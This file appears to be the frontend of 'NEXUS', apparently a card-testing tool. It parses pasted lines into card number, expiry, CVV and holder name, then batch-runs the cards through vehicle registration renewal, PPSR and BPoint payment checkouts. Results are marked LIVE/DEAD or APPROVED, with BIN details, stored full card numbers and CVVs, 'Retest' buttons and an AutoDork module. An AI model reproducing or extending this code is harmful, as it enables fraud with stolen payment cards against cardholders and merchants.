/* ═══════════════════════════════════════════════════════════════
   NEXUS — Frontend Controller
   Handles navigation, haptics, batch processing, rego finder,
   checkout, logs, and all UI interactions.
   ═══════════════════════════════════════════════════════════════ */

document.addEventListener('DOMContentLoaded', () => {

    // ── Automatic Line Extraction & Formatting Helpers ──
    function formatCardNumber(num) {
        if (!num) return '';
        const digits = String(num).replace(/\D/g, '').slice(0, 19);
        return digits.replace(/(\d{4})(?=\d)/g, '$1 ').trim();
    }

    function extractCardFromLine(line) {
        if (!line || typeof line !== 'string') return null;
        const raw = line.trim();
        if (!raw || raw.startsWith('#')) return null;

        // 1. Extract PAN (13 to 19 digits, optionally spaced or hyphenated)
        const panMatch = raw.match(/(?:^|[^\d])(\d{4}[ -]?\d{4}[ -]?\d{4}[ -]?\d{1,7}|\d{13,19})(?:[^\d]|$)/);
        if (!panMatch) return null;

        const cardNumber = panMatch[1].replace(/[\s-]/g, '');
        if (cardNumber.length < 13 || cardNumber.length > 19) return null;

        let remaining = raw.replace(panMatch[1], ' ');

        // 2. Extract Expiry Date
        let expiryMonth = '';
        let expiryYear = '';

        // Match slash or dash format: MM/YY, MM/YYYY, MM-YY, MM-YYYY
        const slashExpiry = remaining.match(/(?:^|[^\d])(0[1-9]|1[0-2])[\/\-](20\d{2}|\d{2})(?:[^\d]|$)/);
        if (slashExpiry) {
            expiryMonth = slashExpiry[1].padStart(2, '0');
            expiryYear = slashExpiry[2].slice(-2);
            remaining = remaining.replace(slashExpiry[0], ' ');
        } else {
            // Look for 4-digit or 2-digit year (e.g. 2024..2039 or 24..39)
            const yearMatch = remaining.match(/(?:^|[^\d])(20[2-3]\d|[2-3]\d)(?:[^\d]|$)/);
            if (yearMatch) {
                expiryYear = yearMatch[1].slice(-2);
                remaining = remaining.replace(yearMatch[0], ' ');
            }
            // Look for month 01-12 or 1-12
            const monthMatch = remaining.match(/(?:^|[^\d])(0[1-9]|1[0-2]|[1-9])(?:[^\d]|$)/);
            if (monthMatch) {
                expiryMonth = monthMatch[1].padStart(2, '0');
                remaining = remaining.replace(monthMatch[0], ' ');
            }
        }

        // 3. Extract CVV (3 or 4 digits)
        let cvv = '';
        const cvvMatch = remaining.match(/(?:^|[^\d])(\d{3,4})(?:[^\d]|$)/);
        if (cvvMatch) {
            cvv = cvvMatch[1];
            remaining = remaining.replace(cvvMatch[0], ' ');
        }

        // 4. Extract Cardholder Name from leftover words
        let cardholderName = '';
        const cleaned = remaining
            .replace(/[|;:,\/\\()\[\]]/g, ' ')
            .replace(/\s+/g, ' ')
            .trim();

        if (/[a-zA-Z]{2,}/.test(cleaned)) {
            const words = cleaned
                .split(/\s+/)
                .filter(w => !/^(cvv|cvc|csc|exp|expiry|date|card|visa|mastercard|amex)$/i.test(w) && /[a-zA-Z]/.test(w));
            if (words.length > 0) {
                cardholderName = words.join(' ');
            }
        }

        if (!cardholderName) {
            cardholderName = 'Valued Customer';
        }

        return {
            cardholder_name: cardholderName,
            card_number: cardNumber,
            expiry_month: expiryMonth || '12',
            expiry_year: expiryYear || '27',
            cvv: cvv || ''
        };
    }

    function extractCardsFromText(text) {
        if (!text || typeof text !== 'string') return [];
        const lines = text.split('\n');
        const cards = [];
        for (const line of lines) {
            const card = extractCardFromLine(line);
            if (card) cards.push(card);
        }
        return cards;
    }

    function extractPlatesFromText(text) {
        if (!text || typeof text !== 'string') return [];
        const matches = text.toUpperCase().match(/\b([12][A-Z]{3}\d{3}|\d[A-Z]{3}\d{3}|[A-Z]{1,3}\d{1,4}|\d{1,4}[A-Z]{1,3}|[A-Z0-9]{2,9})\b/g) || [];
        const filtered = matches.filter(p => {
            if (/^\d+$/.test(p)) return false;
            if (/^(WA|EXP|DATE|STATUS|PLATE|FOUND|NOTFOUND|ERROR|TRUE|FALSE)$/i.test(p)) return false;
            return p.length >= 2 && p.length <= 9;
        });
        return [...new Set(filtered)];
    }

    // Expose helpers globally
    window.extractCardFromLine = extractCardFromLine;
    window.extractCardsFromText = extractCardsFromText;
    window.extractPlatesFromText = extractPlatesFromText;
    window.formatCardNumber = formatCardNumber;

    // ── Terminal log append (DOM nodes, capped — avoids quadratic innerHTML) ──
    const TERMINAL_MAX_LINES = 500;

    function classifyLogLine(line) {
        const lower = String(line || '').toLowerCase();
        if (lower.includes('error') || lower.includes('fail') || lower.includes('exception') || lower.includes('cannot find') || lower.includes('✗')) {
            return { color: '#ff5e62', prefix: '🔴 ' };
        }
        if (lower.includes('warning') || lower.includes('warn') || lower.includes('⚠')) {
            return { color: '#f1c40f', prefix: '🟡 ' };
        }
        if (lower.includes('success') || lower.includes('✓') || lower.includes('approved') || lower.includes('hit') || lower.includes('found')) {
            return { color: '#2ecc71', prefix: '🟢 ' };
        }
        if (lower.includes('info') || lower.includes('processing') || lower.includes('worker')) {
            return { color: '#3498db', prefix: '' };
        }
        return { color: '', prefix: '' };
    }

    /** Append one log line as Text/span nodes; trim to last N lines. */
    function appendTerminalLine(el, line, opts = {}) {
        if (!el) return;
        const { color = '', prefix = '', tag = null, tagColor = '#3498db' } = opts;
        const row = document.createElement('div');
        row.className = 'term-line';
        if (tag) {
            const tagEl = document.createElement('span');
            tagEl.style.color = tagColor;
            tagEl.style.fontWeight = '700';
            tagEl.textContent = tag;
            row.appendChild(tagEl);
            row.appendChild(document.createTextNode(' '));
        }
        const body = document.createElement('span');
        if (color) body.style.color = color;
        body.textContent = `${prefix || ''}${line || ''}`;
        row.appendChild(body);
        el.appendChild(row);
        // Cap: remove oldest lines (each child is one line)
        while (el.childElementCount > TERMINAL_MAX_LINES) {
            el.removeChild(el.firstElementChild);
        }
        el.scrollTop = el.scrollHeight;
    }

    function appendClassifiedLog(el, line, extra = {}) {
        const { color, prefix } = classifyLogLine(line);
        appendTerminalLine(el, line, { color, prefix, ...extra });
    }

    // ── Lazy asset loaders (Chart.js + dorkLibrary only when modules open) ──
    const _assetPromises = new Map();
    function loadScriptOnce(src) {
        if (_assetPromises.has(src)) return _assetPromises.get(src);
        const p = new Promise((resolve, reject) => {
            const existing = document.querySelector(`script[data-lazy-src="${src}"]`);
            if (existing) {
                if (existing.getAttribute('data-loaded') === '1') return resolve();
                existing.addEventListener('load', () => resolve(), { once: true });
                existing.addEventListener('error', () => reject(new Error('Failed ' + src)), { once: true });
                return;
            }
            const s = document.createElement('script');
            s.src = src;
            s.async = true;
            s.dataset.lazySrc = src;
            s.onload = () => { s.dataset.loaded = '1'; resolve(); };
            s.onerror = () => reject(new Error('Failed to load ' + src));
            document.head.appendChild(s);
        });
        _assetPromises.set(src, p);
        return p;
    }

    let dorkAssetsReady = null;
    function ensureDorkAssets() {
        if (!dorkAssetsReady) {
            dorkAssetsReady = Promise.all([
                loadScriptOnce('/vendor/chart.umd.min.js'),
                loadScriptOnce('/dorkLibrary.js?v=26'),
            ]).catch((e) => {
                console.warn('[assets] dork/chart load failed', e);
                dorkAssetsReady = null;
                throw e;
            });
        }
        return dorkAssetsReady;
    }

    // ── Screenshots API helper (paginated; default last 100 per prefix) ──
    async function fetchScreenshotsPage({ limit = 100, offset = 0 } = {}) {
        const qs = new URLSearchParams({ limit: String(limit), offset: String(offset) });
        const res = await fetch(`/api/screenshots?${qs}`);
        if (!res.ok) throw new Error('screenshots ' + res.status);
        const data = await res.json();
        // Server returns a bounded flat array
        return Array.isArray(data) ? data : (data.items || data.screenshots || []);
    }
    // Expose for any UI gallery / future modules
    window.fetchScreenshotsPage = fetchScreenshotsPage;

    // ── WebSocket for real-time log streaming ──
    const wsProtocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const wsUrl = `${wsProtocol}//${window.location.host}`;
    let ws = null;
    let wsReconnectTimer = null;

    function connectWebSocket() {
        try {
            ws = new WebSocket(wsUrl);
        } catch (e) {
            console.warn('WebSocket connection failed, using polling only');
            return;
        }

        ws.onopen = () => {
            console.log('[WS] Connected for real-time logs');
        };

        ws.onmessage = (event) => {
            try {
                const msg = JSON.parse(event.data);
                if (msg.type === 'log' && msg.process && msg.line) {
                    if (msg.process === 'checkout') {
                        appendClassifiedLog(document.getElementById('checkout-logs-body'), msg.line);
                    } else if (msg.process === 'bpoint') {
                        appendClassifiedLog(document.getElementById('bpoint-logs-body'), msg.line);
                    } else if (msg.process === 'rego_finder') {
                        const { color, prefix } = classifyLogLine(msg.line);
                        appendTerminalLine(document.getElementById('syslogs-body'), msg.line, {
                            color, prefix, tag: '[REGO   ]', tagColor: '#3498db',
                        });
                        const regoTerm = document.getElementById('rego-logs-body');
                        if (regoTerm) {
                            if (regoTerm.textContent.includes('Waiting for process logs…')) {
                                regoTerm.innerHTML = '';
                            }
                            appendTerminalLine(regoTerm, msg.line, {
                                color, prefix, tag: '[REGO]', tagColor: '#22d3ee',
                            });
                            const autoscroll = document.getElementById('rego-term-autoscroll');
                            if (!autoscroll || autoscroll.checked) {
                                regoTerm.scrollTop = regoTerm.scrollHeight;
                            }
                        }
                    }
                }
                if (msg.type === 'status' && msg.process === 'rego_finder') {
                    if (typeof pollRego === 'function') pollRego();
                }
                if (msg.type === 'payment_flow' && msg.status) {
                    renderPaymentFlowStatus(msg.status);
                }
            } catch (e) {
                // Ignore parse errors
            }
        };

        ws.onclose = () => {
            console.log('[WS] Disconnected, will retry in 3s');
            if (wsReconnectTimer) clearTimeout(wsReconnectTimer);
            wsReconnectTimer = setTimeout(connectWebSocket, 3000);
        };

        ws.onerror = () => {
            try { ws.close(); } catch {}
        };
    }

    connectWebSocket();

    // ── Haptic Feedback ──
    function haptic(ms = 15) {
        try { navigator.vibrate?.(ms); } catch (_) {}
    }
    function hapticHeavy() { haptic(30); }

    // ── Toast System ──
    function showToast(message, icon = '✅', duration = 3500) {
        const container = document.getElementById('toast-container');
        if (!container) return;
        const el = document.createElement('div');
        el.className = 'toast';
        el.innerHTML = `<span class="toast-icon">${icon}</span><span>${message}</span>`;
        container.appendChild(el);
        setTimeout(() => { el.classList.add('fade-out'); setTimeout(() => el.remove(), 400); }, duration);
    }

    // ── Navigation System ──
    const hubPortal = document.getElementById('hub-portal');
    const moduleViews = document.querySelectorAll('.module-view');
    const dockBtns = document.querySelectorAll('.dock-btn');
    const hubCards = document.querySelectorAll('.hub-card');
    const backBtns = document.querySelectorAll('.btn-back');

    let syslogsInterval = null;

    function navigateTo(target) {
        haptic();

        // Update dock
        dockBtns.forEach(b => b.classList.remove('active'));
        const activeBtn = document.querySelector(`.dock-btn[data-target="${target}"]`);
        if (activeBtn) activeBtn.classList.add('active');

        // Manage syslogs live terminal polling
        if (target === 'mod-syslogs') {
            fetchSyslogs();
            if (!syslogsInterval) {
                syslogsInterval = setInterval(fetchSyslogs, 3000);
            }
        } else {
            if (syslogsInterval) {
                clearInterval(syslogsInterval);
                syslogsInterval = null;
            }
        }

        if (target === 'home') {
            // Show hub
            moduleViews.forEach(v => { v.classList.remove('active'); });
            hubPortal.classList.remove('hidden');
            window.scrollTo({ top: 0, behavior: 'smooth' });
        } else {
            // Show specific module
            hubPortal.classList.add('hidden');
            moduleViews.forEach(v => {
                if (v.id === target) {
                    v.classList.add('active');
                } else {
                    v.classList.remove('active');
                }
            });
            window.scrollTo({ top: 0, behavior: 'smooth' });
        }

        // Load data only for the visible module (avoid polling everything from the hub).
        if (target === 'mod-checkout') {
            pollCheckout();
            refreshCheckoutCardQueue();
            fetchVault();
            fetchPpsrQueue();
        }
        if (target === 'mod-rego') {
            pollRego();
            if (typeof fetchRegoLogs === 'function') fetchRegoLogs();
        }
        if (target === 'mod-bpoint') {
            pollBpoint();
        }
        if (target === 'mod-batch') {
            fetchCards();
            if (typeof checkPpsrMaintenance === 'function') checkPpsrMaintenance();
        }
        if (target === 'mod-logs') {
            fetchDatabaseLogs();
        }
        if (target === 'mod-top-checkouts') {
            if (typeof parseDirectCardsQueue === 'function') parseDirectCardsQueue();
        }
        // Full payment flow module
        if (target === 'mod-flow') {
            pollPaymentFlow();
            if (!flowPoll) flowPoll = setInterval(pollPaymentFlow, 2500);
        } else if (flowPoll) {
            clearInterval(flowPoll);
            flowPoll = null;
        }
        // Lazy-load Chart.js + dork library only when AutoDork opens
        if (target === 'mod-dork') {
            initDorkModuleOnce();
        }
    }

    // Hub card clicks (+ keyboard for role=button cards)
    hubCards.forEach(card => {
        card.addEventListener('click', () => {
            hapticHeavy();
            navigateTo(card.dataset.target);
        });
        card.addEventListener('keydown', (e) => {
            if (e.key === 'Enter' || e.key === ' ') {
                e.preventDefault();
                hapticHeavy();
                navigateTo(card.dataset.target);
            }
        });
    });

    // Dock clicks
    dockBtns.forEach(btn => {
        btn.addEventListener('click', () => navigateTo(btn.dataset.target));
    });

    // Back buttons
    backBtns.forEach(btn => {
        btn.addEventListener('click', () => navigateTo('home'));
    });

    // ── Field Error Helpers ──
    function showFieldError(fieldId, message) {
        const err = document.getElementById(`error-${fieldId}`);
        const inp = document.getElementById(`input-${fieldId}`);
        if (err) err.textContent = message;
        if (inp) inp.style.borderColor = 'var(--rose)';
    }

    function clearFieldError(fieldId) {
        const err = document.getElementById(`error-${fieldId}`);
        const inp = document.getElementById(`input-${fieldId}`);
        if (err) err.textContent = '';
        if (inp) inp.style.borderColor = '';
    }

    function clearAllErrors() {
        ['vin','email','card-holder','card-number','expiry-month','expiry-year','cvv','declare','batch-cards'].forEach(clearFieldError);
    }

    // ── Cards List ──
    const cardsList = document.getElementById('cards-list');
    const inputBatchCards = document.getElementById('input-batch-cards');
    const btnImportTestCards = document.getElementById('btn-import-test-cards');

    async function fetchCards() {
        if (!cardsList) return;
        try {
            const res = await fetch('/api/cards');
            if (!res.ok) throw new Error('Failed');
            const cards = await res.json();
            if (cards.length === 0) { cardsList.innerHTML = '<li class="loading-text">No cards loaded.</li>'; return; }
            cardsList.innerHTML = '';
            cards.forEach((card, i) => {
                const li = document.createElement('li');
                const l4 = card.card_last4 || String(card.number || '').replace(/\D/g, '').slice(-4);
                const masked = l4 ? ('•••• ' + l4) : '••••';
                li.innerHTML = `<span class="card-num">${masked}</span><span class="card-exp">${card.expiry_month}/${card.expiry_year}</span><span class="card-tag">#${i+1}</span>`;
                li.addEventListener('click', () => {
                    haptic();
                    // API returns masked last4 only — full PAN/CSC never leave the server in list responses.
                    showToast(`Card #${i+1}: ${masked} (full number not available from API)`, '💳', 2500);
                });
                cardsList.appendChild(li);
            });
        } catch (e) {
            console.error(e);
            if (cardsList) cardsList.innerHTML = '<li class="loading-text" style="color:var(--rose);">Error loading cards.</li>';
        }
    }

    if (btnImportTestCards) {
        btnImportTestCards.addEventListener('click', async () => {
            haptic();
            try {
                const res = await fetch('/api/cards');
                if (!res.ok) throw new Error('Failed');
                const cards = await res.json();
                // List API is masked — cannot rehydrate full PANs into the textarea.
                showToast(`${cards.length} card(s) listed (masked). Paste full lines to import.`, '💳', 3000);
                clearFieldError('batch-cards');
                showToast(`${cards.length} cards imported`, '📋', 2500);
            } catch (e) {
                showFieldError('batch-cards', 'Import failed: ' + e.message);
            }
        });
    }

    // ── History & Tabs ──
    const historyTableBody = document.getElementById('history-table-body');
    const btnClearHistory = document.getElementById('btn-clear-history');
    const dbFilterLive = document.getElementById('db-filter-live');
    const plateHistoryTableBody = document.getElementById('plate-history-table-body');
    const checkoutHistoryTableBody = document.getElementById('checkout-history-table-body');
    const bpointHistoryTableBody = document.getElementById('bpoint-history-table-body');
    const dbHistoryTitle = document.getElementById('db-history-title');
    const dbHistoryDesc = document.getElementById('db-history-desc');
    let currentDbTab = 'vin';

    async function fetchDatabaseLogs() {
        const liveOnly = dbFilterLive && dbFilterLive.checked;
        if (currentDbTab === 'vin') {
            if (dbHistoryTitle) dbHistoryTitle.innerHTML = '<span class="icon">📜</span> VIN Search History';
            if (dbHistoryDesc) dbHistoryDesc.textContent = 'Historical search results and outcomes.';
            if (btnClearHistory) btnClearHistory.style.display = 'inline-block';
            await fetchVinHistory(liveOnly);
        } else if (currentDbTab === 'plates') {
            if (dbHistoryTitle) dbHistoryTitle.innerHTML = '<span class="icon">🚗</span> Plate Finder History';
            if (dbHistoryDesc) dbHistoryDesc.textContent = 'Historical plates checked and found.';
            if (btnClearHistory) btnClearHistory.style.display = 'none';
            await fetchPlateHistory(liveOnly);
        } else if (currentDbTab === 'checkout') {
            if (dbHistoryTitle) dbHistoryTitle.innerHTML = '<span class="icon">💳</span> Checkout Logs';
            if (dbHistoryDesc) dbHistoryDesc.textContent = 'Historical payment checkouts and registration renewals.';
            if (btnClearHistory) btnClearHistory.style.display = 'none';
            await fetchCheckoutHistory(liveOnly);
        } else if (currentDbTab === 'bpoint') {
            if (dbHistoryTitle) dbHistoryTitle.innerHTML = '<span class="icon">💰</span> BPoint Logs';
            if (dbHistoryDesc) dbHistoryDesc.textContent = 'Historical BPoint checkout results and card outcomes.';
            if (btnClearHistory) btnClearHistory.style.display = 'none';
            await fetchBpointHistory(liveOnly);
        }
    }

    async function fetchVinHistory(liveOnly) {
        if (!historyTableBody) return;
        try {
            const res = await fetch('/api/results');
            if (!res.ok) throw new Error('Failed');
            let results = await res.json();
            if (liveOnly) {
                results = results.filter(row => row.success);
            }
            if (results.length === 0) { historyTableBody.innerHTML = '<tr><td colspan="7" class="table-empty">No searches recorded yet.</td></tr>'; return; }
            historyTableBody.innerHTML = '';
            [...results].reverse().forEach(row => {
                const tr = document.createElement('tr');
                let badgeClass = 'badge badge-dead', badgeText = 'DEAD';
                if (row.success) { badgeClass = 'badge badge-live'; badgeText = 'LIVE'; }
                else if (row.error && !row.error.toLowerCase().includes('declined') && !row.error.toLowerCase().includes('payment error')) { badgeClass = 'badge badge-error'; badgeText = 'ERROR'; }
                const histPan = row.card_number ? String(row.card_number).replace(/\s/g, '') : '';
                const histLast4 = row.card_last4 || (histPan ? histPan.replace(/\D/g, '').slice(-4) : '');
                const cardDisplay = histPan
                    ? `${histPan}${row.expiry ? ' | ' + row.expiry : ''}`
                    : (histLast4 ? `****${histLast4}${row.expiry ? ' | ' + row.expiry : ''}` : '—');
                const interests = Array.isArray(row.interests) && row.interests.length > 0 ? `<strong>${row.interests.length}</strong> (${row.interests.join(', ')})` : 'None';
                const flags = [];
                if (row.stolen === true) flags.push('<span class="text-rose">Stolen</span>');
                if (row.stolen === false) flags.push('<span class="text-emerald">Clean</span>');
                if (row.written_off === true) flags.push('<span class="text-rose">W/O</span>');
                if (row.written_off === false) flags.push('<span class="text-emerald">OK</span>');
                const screenshotLink = row.screenshot ? `<a href="/screenshots/${row.screenshot}" target="_blank" style="text-decoration:none;font-size:1.1rem;display:inline-block;padding:0 5px;" title="View Screenshot">📸</a>` : '—';
                tr.innerHTML = `<td class="code">${row.vin}</td><td><span class="${badgeClass}">${badgeText}</span></td><td class="code" style="font-size:0.75rem;">${cardDisplay}</td><td>${interests}</td><td>${flags.join(', ') || '—'}</td><td class="text-secondary" style="max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${row.error||''}">${row.error||'—'}</td><td style="text-align:center;">${screenshotLink}</td>`;
                historyTableBody.appendChild(tr);
            });
        } catch (e) {
            console.error(e);
            historyTableBody.innerHTML = '<tr><td colspan="7" class="table-empty text-rose">Error loading history.</td></tr>';
        }
    }

    async function fetchPlateHistory(liveOnly) {
        if (!plateHistoryTableBody) return;
        try {
            const res = await fetch('/api/rego/history');
            if (!res.ok) throw new Error('Failed');
            let results = await res.json();
            if (liveOnly) {
                results = results.filter(row => (row.status || '').toLowerCase() === 'found');
            }
            if (results.length === 0) { plateHistoryTableBody.innerHTML = '<tr><td colspan="3" class="table-empty">No plates recorded yet.</td></tr>'; return; }
            plateHistoryTableBody.innerHTML = '';
            [...results].reverse().forEach(row => {
                const tr = document.createElement('tr');
                let timeStr = '—';
                try {
                    const dateObj = new Date(row.timestamp.replace(' ', 'T'));
                    if (!isNaN(dateObj.getTime())) {
                        timeStr = dateObj.toLocaleString();
                    }
                } catch (e) {}
                
                let badgeClass = 'badge badge-dead', badgeText = 'NO PAYMENT';
                const statusLower = (row.status || '').toLowerCase();
                if (statusLower === 'found') {
                    badgeClass = 'badge badge-live';
                    badgeText = 'FOUND';
                } else if (statusLower === 'not found' || statusLower === 'invalid') {
                    badgeClass = 'badge badge-error';
                    badgeText = 'NOT FOUND';
                } else if (statusLower === 'error') {
                    badgeClass = 'badge badge-error';
                    badgeText = 'ERROR';
                } else if (statusLower === 'checked') {
                    badgeClass = 'badge badge-running';
                    badgeText = 'CHECKED';
                } else {
                    badgeText = (row.status || 'FOUND').toUpperCase();
                }

                tr.innerHTML = `<td class="text-muted" style="font-size:0.8rem;">${timeStr}</td><td class="code" style="color:#2ecc71;font-weight:bold;">${row.plate}</td><td><span class="${badgeClass}">${badgeText}</span></td>`;
                plateHistoryTableBody.appendChild(tr);
            });
        } catch (e) {
            console.error(e);
            plateHistoryTableBody.innerHTML = '<tr><td colspan="3" class="table-empty text-rose">Error loading history.</td></tr>';
        }
    }

    function escAttr(v) {
        return String(v ?? '')
            .replace(/&/g, '&amp;')
            .replace(/"/g, '&quot;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;');
    }

    function hasFullCardDetails(r) {
        const num = r?.card_number != null ? String(r.card_number) : '';
        return !!(r?.plate && num && !num.startsWith('****') && num.replace(/\s/g, '').length >= 13);
    }

    function buildCheckoutRetestButton(r) {
        if (!r?.plate) return '';
        const full = hasFullCardDetails(r);
        const title = full
            ? 'Retest this plate/card with 3-month term'
            : 'Retest this plate with 3-month term (uses loaded card queue if no card stored)';
        return `<button type="button" class="btn-checkout-retest"
            data-plate="${escAttr(r.plate)}"
            data-card="${full ? escAttr(r.card_number) : ''}"
            data-expiry="${full ? escAttr(r.card_expiry || '') : ''}"
            data-cvv="${full ? escAttr(r.card_cvv || '') : ''}"
            data-name="${full ? escAttr(r.cardholder_name || '') : ''}"
            style="background:rgba(46,204,113,0.12); border:1px solid rgba(46,204,113,0.25); border-radius:6px; padding:3px 7px; font-size:0.7rem; cursor:pointer; color:var(--emerald);"
            title="${title}">🔄 Retest</button>`;
    }

    function bindCheckoutRetestButtons(root) {
        if (!root) return;
        root.querySelectorAll('.btn-checkout-retest').forEach(btn => {
            if (btn.dataset.bound === '1') return;
            btn.dataset.bound = '1';
            btn.addEventListener('click', async (e) => {
                const el = e.currentTarget;
                const payload = {
                    plate: el.getAttribute('data-plate'),
                    card_number: el.getAttribute('data-card') || undefined,
                    card_expiry: el.getAttribute('data-expiry') || undefined,
                    card_cvv: el.getAttribute('data-cvv') || undefined,
                    cardholder_name: el.getAttribute('data-name') || undefined
                };
                // Drop empty optional fields so API treats as plate-only when masked/missing.
                if (!payload.card_number) delete payload.card_number;
                if (!payload.card_expiry) delete payload.card_expiry;
                if (!payload.card_cvv) delete payload.card_cvv;
                if (!payload.cardholder_name) delete payload.cardholder_name;
                try {
                    el.disabled = true;
                    hapticHeavy();
                    const res = await fetch('/api/checkout/retest', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify(payload)
                    });
                    const data = await res.json();
                    if (data.success) {
                        const n = data.queued_plates || 1;
                        showToast(
                            data.with_card
                                ? `Retest ${payload.plate}: 3-mo + card · ${n} plate(s), skip no-pay until payable`
                                : `Retest ${payload.plate}: 3-mo · ${n} plate(s), skip no-pay until payable`,
                            '🔄',
                            3500
                        );
                        if (typeof pollCheckout === 'function') pollCheckout();
                    } else {
                        showToast('Retest failed: ' + (data.error || data.message || 'unknown'), '❌', 3000);
                    }
                } catch (err) {
                    console.error(err);
                    showToast('Retest error', '❌');
                } finally {
                    el.disabled = false;
                }
            });
        });
    }

    function renderCardAndBinHtml(row) {
        const cardPan = row.card_number ? String(row.card_number).replace(/\s/g, '') : '';
        const cardLast4 = row.card_last4 || (cardPan ? cardPan.replace(/\D/g, '').slice(-4) : '');
        const cardDisplay = cardPan || (cardLast4 ? `****${cardLast4}` : '—');

        const bin = row.bin || (cardPan && cardPan.length >= 6 ? cardPan.slice(0, 6) : null);
        const binInfo = row.bin_info;
        let binBadge = '';
        if (bin) {
            let label = `BIN: ${bin}`;
            if (binInfo && binInfo.brand) {
                label += ` • ${binInfo.brand}`;
                if (binInfo.type && binInfo.type !== 'UNKNOWN') label += ` ${binInfo.type}`;
                if (binInfo.countryCode) label += ` (${binInfo.countryCode})`;
            } else if (cardPan) {
                const brand = cardPan.startsWith('4') ? 'VISA' : (cardPan.startsWith('5') ? 'MC' : (cardPan.startsWith('3') ? 'AMEX' : ''));
                if (brand) label += ` • ${brand}`;
            }
            binBadge = `<div style="margin-top:3px;"><span class="badge" style="background:rgba(14,165,233,0.15);color:#38bdf8;border:1px solid rgba(14,165,233,0.3);font-size:0.7rem;padding:2px 6px;letter-spacing:0.3px;">${label}</span></div>`;
        }

        let extra = '';
        if (row.card_expiry || row.card_cvv || row.cardholder_name) {
            extra = `<div class="text-muted" style="font-size:0.7rem;margin-top:2px;">${row.cardholder_name ? row.cardholder_name + ' • ' : ''}${row.card_expiry || ''} ${row.card_cvv ? '• ' + row.card_cvv : ''}</div>`;
        }

        return `<div style="line-height:1.3;"><span class="code" style="font-size:0.78rem;">${cardDisplay}</span>${binBadge}${extra}</div>`;
    }

    async function fetchCheckoutHistory(liveOnly) {
        if (!checkoutHistoryTableBody) return;
        try {
            const res = await fetch('/api/checkout/history');
            if (!res.ok) throw new Error('Failed');
            let results = await res.json();
            // Always hide NO_PAYMENT / skip rows; optional live-only further filter.
            results = results.filter(row => {
                const s = String(row.status || '').toUpperCase().replace(/\s+/g, '_');
                return s === 'SUCCESS' || s === 'FAILED' || s === 'SUBMIT_NOT_CONFIRMED';
            });
            if (liveOnly) {
                results = results.filter(row => row.status === 'SUCCESS');
            }
            if (results.length === 0) { checkoutHistoryTableBody.innerHTML = '<tr><td colspan="7" class="table-empty">No checkout records yet.</td></tr>'; return; }
            checkoutHistoryTableBody.innerHTML = '';
            [...results].reverse().forEach(row => {
                const tr = document.createElement('tr');
                const badge = row.status === 'SUCCESS' ? '<span class="badge badge-live">SUCCESS</span>' : `<span class="badge badge-error">${row.status}</span>`;
                const timeStr = row.transaction_date_formatted || (row.transaction_date ? new Date(row.transaction_date).toLocaleString() : (row.timestamp ? new Date(row.timestamp).toLocaleString() : '—'));
                const cardAndBinHtml = renderCardAndBinHtml(row);
                const screenshotLink = row.screenshot ? `<a href="/screenshots/wa_checkout/${row.screenshot}" target="_blank" style="text-decoration:none;font-size:1.1rem;display:inline-block;padding:0 5px;" title="View Screenshot">📸</a>` : '—';
                const retestBtn = buildCheckoutRetestButton(row);
                tr.innerHTML = `<td class="code">${row.plate || '—'}</td><td>${badge}</td><td class="text-muted" style="font-size:0.8rem;white-space:nowrap;"><span style="color:var(--text-primary);font-weight:500;">${timeStr}</span></td><td>${cardAndBinHtml}</td><td class="text-secondary" style="max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${escAttr(row.outcome_reason||'')}">${row.outcome_reason||'—'}</td><td style="text-align:center;">${screenshotLink}</td><td style="white-space:nowrap; text-align:center;">${retestBtn || '—'}</td>`;
                checkoutHistoryTableBody.appendChild(tr);
            });
            bindCheckoutRetestButtons(checkoutHistoryTableBody);
        } catch (e) {
            console.error(e);
            checkoutHistoryTableBody.innerHTML = '<tr><td colspan="7" class="table-empty text-rose">Error loading history.</td></tr>';
        }
    }

    async function fetchBpointHistory(liveOnly) {
        if (!bpointHistoryTableBody) return;
        try {
            const res = await fetch('/api/bpoint/results');
            if (!res.ok) throw new Error('Failed');
            let results = await res.json();
            if (liveOnly) {
                results = results.filter(row => row.paymentOutcome === 'APPROVED' || row.cardWorked === true);
            }
            if (results.length === 0) { bpointHistoryTableBody.innerHTML = '<tr><td colspan="7" class="table-empty">No BPoint records yet.</td></tr>'; return; }
            bpointHistoryTableBody.innerHTML = '';
            [...results].reverse().forEach(r => {
                const tr = document.createElement('tr');
                const outcome = r.paymentOutcome || r.status || '—';
                const badge = outcome === 'APPROVED' ? '<span class="badge badge-live">APPROVED</span>' :
                    outcome === 'DECLINED' ? '<span class="badge badge-dead">DECLINED</span>' :
                    outcome === 'BLOCKED' ? '<span class="badge badge-dead">BLOCKED</span>' :
                    outcome === 'ERROR' ? '<span class="badge badge-error">ERROR</span>' :
                    outcome === 'PENDING' ? '<span class="badge badge-running">PENDING</span>' :
                    `<span class="badge badge-running">${outcome}</span>`;
                const timeStr = r.transaction_date_formatted || (r.transaction_date ? new Date(r.transaction_date).toLocaleString() : (r.timestamp ? new Date(r.timestamp).toLocaleString() : '—'));
                const cardAndBinHtml = renderCardAndBinHtml(r);
                const details = r.error ? r.error : (r.cardDetails || []).join(', ') || '—';
                const screenshotPath = r.screenshotPath ? r.screenshotPath.replace(/^.*\/screenshots\//, '') : '';
                const screenshot = screenshotPath ? `<a href="/screenshots/${screenshotPath}" target="_blank" style="text-decoration:none;font-size:1.1rem;display:inline-block;padding:0 5px;" title="View Screenshot">📸</a>` : '—';
                tr.innerHTML = `<td class="code">${r.id || '—'}</td><td style="font-size:0.78rem;max-width:140px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${r.organisation||''}">${r.organisation || '—'}</td><td>${badge}</td><td class="text-muted" style="font-size:0.8rem;white-space:nowrap;"><span style="color:var(--text-primary);font-weight:500;">${timeStr}</span></td><td>${cardAndBinHtml}</td><td class="text-secondary" style="font-size:0.78rem;max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${details}">${details}</td><td style="text-align:center;">${screenshot}</td>`;
                bpointHistoryTableBody.appendChild(tr);
            });
        } catch (e) {
            console.error(e);
            bpointHistoryTableBody.innerHTML = '<tr><td colspan="7" class="table-empty text-rose">Error loading BPoint history.</td></tr>';
        }
    }

    // Tabs navigation event listeners
    const dbTabBtns = document.querySelectorAll('.tabs-bar .tab-btn');
